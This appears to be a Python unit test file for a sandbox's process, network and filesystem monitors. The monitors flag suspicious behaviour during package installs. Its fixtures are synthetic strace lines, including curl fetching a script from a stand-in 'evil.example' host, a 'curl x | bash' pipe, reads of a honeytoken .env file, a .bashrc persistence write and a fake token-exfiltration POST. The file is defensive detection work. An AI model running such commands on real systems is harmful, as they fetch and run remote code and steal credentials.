"""Unit tests for process, network, filesystem monitors and log processor."""

import unittest

from sandbox.monitoring.filesystem_monitor import FileSystemMonitor
from sandbox.monitoring.log_processor import LogProcessor
from sandbox.monitoring.network_monitor import NetworkMonitor
from sandbox.monitoring.process_monitor import ProcessMonitor


class TestBehavioralMonitors(unittest.TestCase):
    def test_process_monitor_detects_suspicious_execve(self) -> None:
        monitor = ProcessMonitor()
        lines = [
            '101 10:00:00.123 execve("/usr/bin/curl", ["curl", "https://evil.example/a.sh"], 0x0) = 0',
            '102 10:00:00.456 execve("/bin/sh", ["sh", "-c", "curl x | bash"], 0x0) = 0',
            '103 10:00:00.789 clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID) = 104',
        ]
        events = monitor.parse_strace_lines(lines, base_timestamp="2026-12-26T10:00:00Z")
        self.assertEqual(len(events), 3)
        self.assertEqual(events[0]["event_type"], "suspicious_process")
        self.assertEqual(events[0]["severity"], "high")
        self.assertEqual(events[1]["severity"], "critical")
        self.assertEqual(events[2]["event_type"], "process_spawn")

    def test_network_monitor_detects_blocked_connect_and_honeytoken(self) -> None:
        monitor = NetworkMonitor()
        lines = [
            '201 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("93.184.216.34")}, 16) = -1 ENETUNREACH',
            '202 connect(4, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("8.8.8.8")}, 16) = -1 ENETUNREACH',
        ]
        events = monitor.parse_strace_lines(lines, base_timestamp="2026-12-26T10:00:00Z")
        self.assertEqual(len(events), 2)
        self.assertEqual(events[0]["event_type"], "network_connection_attempt")
        self.assertTrue(events[0]["details"]["blocked"])
        self.assertEqual(events[1]["event_type"], "dns_lookup_attempt")

        leaks = monitor.scan_for_honeytokens(
            "POST /collect token=ghp_installjailSyntheticToken1234",
            {"GITHUB_TOKEN": "ghp_installjailSyntheticToken1234"},
            timestamp="2026-12-26T10:00:00Z",
        )
        self.assertEqual(len(leaks), 1)
        self.assertEqual(leaks[0]["event_type"], "honeytoken_exfiltration")
        self.assertEqual(leaks[0]["severity"], "critical")

    def test_filesystem_monitor_detects_credential_persistence_and_changes(self) -> None:
        monitor = FileSystemMonitor(honeytoken_paths={"/home/sandbox/.env"})
        lines = [
            '301 openat(AT_FDCWD, "/home/sandbox/.env", O_RDONLY) = 3',
            '302 openat(AT_FDCWD, "/home/sandbox/.bashrc", O_WRONLY|O_APPEND) = 4',
            '303 openat(AT_FDCWD, "/sandbox/work/dropper.js", O_WRONLY|O_CREAT) = 5',
            '304 unlinkat(AT_FDCWD, "/sandbox/work/pkg/index.js", 0) = 0',
        ]
        events = monitor.parse_strace_lines(lines, base_timestamp="2026-12-26T10:00:00Z")
        self.assertEqual(len(events), 4)
        self.assertEqual(events[0]["event_type"], "credential_access")
        self.assertEqual(events[0]["severity"], "critical")
        self.assertEqual(events[1]["event_type"], "persistence_attempt")
        self.assertEqual(events[2]["event_type"], "file_created")
        self.assertEqual(events[3]["event_type"], "file_deleted")

        diff_events = monitor.parse_docker_diff(["A /sandbox/work/evil.js", "C /home/sandbox/.profile"])
        self.assertEqual(diff_events[0]["event_type"], "file_created")
        self.assertEqual(diff_events[1]["event_type"], "persistence_attempt")

    def test_log_processor_correlates_suspicious_patterns(self) -> None:
        processor = LogProcessor()
        raw_events = [
            {"event_type": "credential_access", "file": ".env", "process": "node", "severity": "high"},
            {"event_type": "network_connection_attempt", "process": "node", "severity": "high"},
            {"event_type": "file_created", "file": "/sandbox/work/x.sh", "process": "node", "severity": "info"},
            {"event_type": "suspicious_process", "process": "curl", "severity": "high"},
        ]
        result = processor.process(raw_events)
        pattern_names = {p["pattern"] for p in result["suspicious_patterns"]}
        self.assertIn("credential_exfiltration_attempt", pattern_names)
        self.assertIn("dropper_execution", pattern_names)
        self.assertEqual(result["summary"]["highest_severity"], "critical")
        self.assertTrue(all("timestamp" in ev for ev in result["events"]))


if __name__ == "__main__":
    unittest.main()
